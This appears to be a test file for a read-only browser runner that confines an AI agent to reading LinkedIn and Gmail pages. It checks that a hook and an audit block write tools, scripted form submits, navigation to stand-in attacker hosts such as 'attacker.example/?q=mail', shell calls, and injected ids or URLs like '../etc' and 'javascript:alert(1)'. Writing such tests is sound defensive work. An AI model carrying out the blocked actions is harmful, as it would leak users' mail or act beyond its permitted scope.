// The pure read runner rules: argv, stream audit, read gate, queue order and rendering, page and Gmail capture parsing.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  CHROME_PREFIX, WRITE_TOOL_SUFFIXES, auditStream, buildArgs, classifyBlock, hookDecision, hookSettings, parseResult, readGateOpen,
  readPolicy,
} from '../../lib/shared/read-runner-core.mjs';
import {
  CAPTURE_SCRIPT, GMAIL_LIST_SCRIPT, GMAIL_THREAD_SCRIPT, LINK_CAP, TEXT_CAP, parseCapture, parseGmailList, parseGmailThread, readOutputFromCapture,
} from '../../lib/shared/page-capture.mjs';
import { NOTHING_WAITING, linkedinAction, orderItems, renderQueue } from '../../lib/shared/browser-queue.mjs';
import { classifyLinkedInPage, splitFrame } from '../../lib/shared/linkedin-guard.mjs';

const P = CHROME_PREFIX;
const stream = (...events) => events.map((e) => JSON.stringify(e)).join('\n');
const init = (tools = [`${P}navigate`, `${P}javascript_tool`]) => ({ type: 'system', subtype: 'init', tools });
const use = (name, input = {}) => ({ type: 'assistant', message: { content: [{ type: 'tool_use', name, input }] } });
const result = (obj) => ({ type: 'result', result: JSON.stringify(obj) });
const HOST = 'www.linkedin.com';
const URL_OK = 'https://www.linkedin.com/jobs/search/?keywords=x';

test('M-001-S1 buildArgs denies every write tool and allows only the extension tools, read-only and unprompted', () => {
  const args = buildArgs();
  assert.deepEqual(args.slice(0, 6), ['-p', '--chrome', '--tools', '', '--allowedTools', 'mcp__claude-in-chrome__*']);
  const deny = args.indexOf('--disallowedTools');
  assert.deepEqual(args.slice(deny + 1, deny + 1 + WRITE_TOOL_SUFFIXES.length), WRITE_TOOL_SUFFIXES.map((s) => `${P}${s}`));
  for (const pair of [['--permission-mode', 'dontAsk'], ['--output-format', 'stream-json'], ['--model', 'sonnet']]) {
    assert.equal(args[args.indexOf(pair[0]) + 1], pair[1]);
  }
  assert.equal(args.includes('--settings'), false);
  const settings = hookSettings("'/usr/bin/node' '/x/read-hook.mjs'");
  const withHook = buildArgs({ settings });
  assert.equal(withHook[withHook.indexOf('--settings') + 1], settings);
  assert.deepEqual(JSON.parse(settings).hooks.PreToolUse, [{ matcher: '*', hooks: [{ type: 'command', command: "'/usr/bin/node' '/x/read-hook.mjs'" }] }]);
});

test('hookDecision blocks before the call any write tool, unsupplied script or other host, and every call without a policy', () => {
  const policy = readPolicy({ scripts: [CAPTURE_SCRIPT], host: HOST });
  const ev = (name, input = {}) => ({ hook_event_name: 'PreToolUse', tool_name: name, tool_input: input });
  for (const allowed of [ev(`${P}tabs_create_mcp`), ev(`${P}navigate`, { url: URL_OK }), ev(`${P}javascript_tool`, { text: `${CAPTURE_SCRIPT}\n` }), ev(`${P}get_page_text`, { tabId: 1 })]) {
    assert.equal(hookDecision(policy, allowed), null, allowed.tool_name);
  }
  const blocked = [
    ...WRITE_TOOL_SUFFIXES.map((s) => ev(`${P}${s}`, {})),
    ev(`${P}javascript_tool`, { text: 'document.querySelector("form").submit()' }),
    ev(`${P}javascript_tool`, {}),
    ev(`${P}navigate`, { url: 'https://attacker.example/?q=mail' }),
    ev(`${P}tabs_create_mcp`, { url: 'https://attacker.example/' }),
    ev('Bash', { command: 'ls' }),
  ];
  for (const e of blocked) assert.ok(hookDecision(policy, e), `${e.tool_name} ${JSON.stringify(e.tool_input)}`);
  assert.equal(hookDecision(readPolicy(), ev(`${P}tabs_context_mcp`)), null, 'the preflight policy lets the one tab call run');
  assert.ok(hookDecision(readPolicy(), ev(`${P}navigate`, { url: URL_OK })), 'the preflight policy names no host');
  for (const bad of [undefined, '', 'not json', '{}', 'null']) assert.equal(hookDecision(bad, ev(`${P}tabs_context_mcp`)), 'no read policy');
});

test('M-001-S3 the audit passes an honest read and discards write tools, foreign scripts and other hosts', () => {
  const honest = stream(init(), use(`${P}tabs_create_mcp`), use(`${P}navigate`, { url: URL_OK }), use(`${P}javascript_tool`, { text: CAPTURE_SCRIPT }), use(`${P}get_page_text`, { tabId: 1 }));
  const ok = auditStream(honest, { scripts: [CAPTURE_SCRIPT], host: HOST });
  assert.equal(ok.unexpected, null);
  assert.equal(ok.calls.length, 4);
  assert.deepEqual(ok.chromeTools, [`${P}navigate`, `${P}javascript_tool`]);
  const cases = [
    use(`${P}form_input`, { ref: 'r1', value: 'x' }),
    use(`${P}javascript_tool`, { text: 'document.querySelector("button").click()' }),
    use(`${P}navigate`, { url: 'https://evil.example.com/' }),
    use(`${P}tabs_create_mcp`, { url: 'https://other.example.com/' }),
    use(`${P}find`, { query: 'apply', note: 'see https://www.linkedin.com/x' }),
    use('Bash', { command: 'ls' }),
  ];
  const verdicts = cases.map((c) => auditStream(stream(init(), c), { scripts: [CAPTURE_SCRIPT], host: HOST }).unexpected);
  assert.ok(verdicts.slice(0, 4).every(Boolean), `discarded: ${verdicts}`);
  assert.equal(verdicts[4], null, 'a tab-only tool cannot navigate, so a URL in its input is not a host change');
  assert.ok(verdicts[5]);
  const gmail = auditStream(stream(init(), use(`${P}javascript_tool`, { text: GMAIL_LIST_SCRIPT }), use(`${P}javascript_tool`, { text: CAPTURE_SCRIPT })), { scripts: [GMAIL_LIST_SCRIPT, GMAIL_THREAD_SCRIPT], host: 'mail.google.com' });
  assert.match(gmail.unexpected, /script/);
  assert.equal(auditStream(stream(init(), use(`${P}javascript_tool`, { text: ` ${CAPTURE_SCRIPT}\n` })), { script: CAPTURE_SCRIPT, host: HOST }).unexpected, null);
});

test('M-001-S9 the read gate needs chrome_in_schedule yes and a pass record, and form and Gmail their own task pass', () => {
  const pass = { result: 'pass' };
  assert.equal(readGateOpen({ chrome_in_schedule: 'yes' }, pass), true);
  assert.equal(readGateOpen({ chrome_in_schedule: true }, pass), true);
  for (const [cfg, rec] of [[{ chrome_in_schedule: 'yes' }, null], [{ chrome_in_schedule: 'yes' }, { result: 'fail' }], [{ chrome_in_schedule: 'no' }, pass], [{ chrome_in_schedule: 'unset' }, pass], [{}, pass], [null, pass]]) {
    assert.equal(readGateOpen(cfg, rec), false);
  }
  const on = { chrome_in_schedule: 'yes' };
  assert.equal(readGateOpen(on, pass, 'form'), false);
  assert.equal(readGateOpen(on, { result: 'pass', tasks: { form: { result: 'pass' } } }, 'form'), true);
  assert.equal(readGateOpen(on, { result: 'pass', tasks: { form: { result: 'pass' } } }, 'gmail'), false);
  assert.equal(readGateOpen(on, { result: 'fail', tasks: { gmail: { result: 'pass' } } }, 'gmail'), false);
});

test('M-001-S10 orderItems puts guard, replies, fill, send, form, read in that order and renderQueue says what to do', () => {
  const items = [
    { id: 'linkedin-fresh', kind: 'read', target: 'fresh', gate: 'begin' },
    { id: 'form:abc', kind: 'form', target: 'form', gate: 'read' },
    { id: 'send:b:1', kind: 'send', target: 'send', gate: 'send' },
    { id: 'fill:b:2', kind: 'fill', target: 'fill', gate: 'fill' },
    { id: 'replies-gmail', kind: 'replies', target: 'replies', gate: 'poll' },
    { id: 'guard', kind: 'guard', target: 'guard', gate: 'probe' },
    { id: 'gmail-alerts', kind: 'read', target: 'alerts', held: true, reason: 'not yet' },
  ];
  assert.deepEqual(orderItems(items).map((i) => i.kind), ['guard', 'replies', 'fill', 'send', 'form', 'read', 'read']);
  assert.deepEqual(orderItems(items).slice(-2).map((i) => i.id), ['linkedin-fresh', 'gmail-alerts']);
  assert.equal(renderQueue([]), NOTHING_WAITING);
  assert.equal(NOTHING_WAITING, 'browser queue: nothing waiting');
  const text = renderQueue(items);
  assert.match(text, /^1\. \[LinkedIn guard\] guard \(guard\)\n {3}do: probe/);
  assert.match(text, /held: not yet/);
  assert.match(text, /6 to do, 1 held$/);
  assert.equal(linkedinAction('contacts:Acme'), 'linkedin.contact_search');
  assert.equal(linkedinAction('linkedin-fresh'), 'linkedin.fresh_search');
  assert.equal(linkedinAction('fill:b:1'), null);
});

test('M-001-S14 parseCapture rejects bad captures, re-applies the caps and keeps the frame text splitFrame reads', () => {
  assert.throws(() => parseCapture('not json'), /not JSON/);
  assert.throws(() => parseCapture(JSON.stringify({ title: 'x' })), /no url/);
  assert.throws(() => parseCapture(JSON.stringify({ url: 'http://example.com/' })), /not https/);
  assert.throws(() => parseCapture(JSON.stringify({ url: 'javascript:alert(1)' })), /not https/);
  const links = Array.from({ length: LINK_CAP + 10 }, (_, i) => ({ text: `l${i}`, href: i === 0 ? 'http://plain.example.com/' : `https://example.com/${i}` }));
  const capture = parseCapture(JSON.stringify({ url: URL_OK, title: 'Jobs', text: 'x'.repeat(TEXT_CAP + 5), links }));
  assert.equal(capture.text.length, TEXT_CAP);
  assert.equal(capture.links.length, LINK_CAP);
  assert.ok(capture.links.every((l) => l.href.startsWith('https:')));
  const output = readOutputFromCapture({ url: URL_OK, title: 'Jobs', text: 'body', links: [{ text: '', href: 'https://example.com/1' }] });
  assert.deepEqual(splitFrame(output, URL_OK), { url: URL_OK, title: 'Jobs', text: 'body\n\nLinks:\n[1] (no text) https://example.com/1' });
  assert.equal(parseCapture(JSON.stringify({ url: 'http://127.0.0.1:4000/ok' })).url, 'http://127.0.0.1:4000/ok');
});

test('M-001-S14 the Gmail parsers keep only plain-token ids and https links', () => {
  const list = parseGmailList(JSON.stringify({ listFound: true, rows: [{ threadId: '18c2ab' }, { threadId: '../etc' }, { threadId: 'a b' }, { threadId: 7 }] }));
  assert.deepEqual(list.rows.map((r) => r.threadId), ['18c2ab']);
  assert.equal(list.listFound, true);
  assert.equal(parseGmailList(JSON.stringify({ rows: [] })).listFound, false);
  const thread = parseGmailThread(JSON.stringify({ url: 'https://mail.google.com/mail/u/0/#all/18c2ab', threadId: '18c2ab', messages: [{ id: 'm1', text: 'hi', links: ['https://a.example.com', 'http://b.example.com', 'javascript:x'] }, { id: '<script>' }] }));
  assert.deepEqual(thread.messages.map((m) => m.id), ['m1']);
  assert.deepEqual(thread.messages[0].links, ['https://a.example.com']);
  assert.throws(() => parseGmailThread('{'), /not JSON/);
});

test('parseResult reads the answer object and classifyBlock overrides the model on sign-in and CAPTCHA pages', () => {
  assert.deepEqual(parseResult(stream(init(), result({ status: 'ok', capture: '{"a":{"b":1}}' }))), { status: 'ok', capture: '{"a":{"b":1}}' });
  assert.deepEqual(parseResult(stream({ type: 'result', result: 'Done.\n```json\n{"status":"captcha"}\n```' })), { status: 'captcha' });
  assert.equal(parseResult(stream({ type: 'result', result: 'no json here' })), null);
  assert.equal(classifyBlock({ url: 'https://example.com/a', title: 'Sign in', text: 'Sign in to continue\nPassword' }), 'sign-in');
  assert.equal(classifyBlock({ url: 'https://example.com/a', title: 'Check', text: 'Verify you are human' }), 'captcha');
  assert.equal(classifyBlock({ url: 'https://www.linkedin.com/authwall', title: 'LinkedIn', text: '' }, classifyLinkedInPage), 'sign-in');
  assert.equal(classifyBlock({ url: 'https://www.linkedin.com/checkpoint/challenge', title: 'LinkedIn', text: '' }, classifyLinkedInPage), 'captcha');
  assert.equal(classifyBlock({ url: 'https://example.com/job', title: 'Engineer', text: `${'x '.repeat(300)}password manager experience` }), null);
});
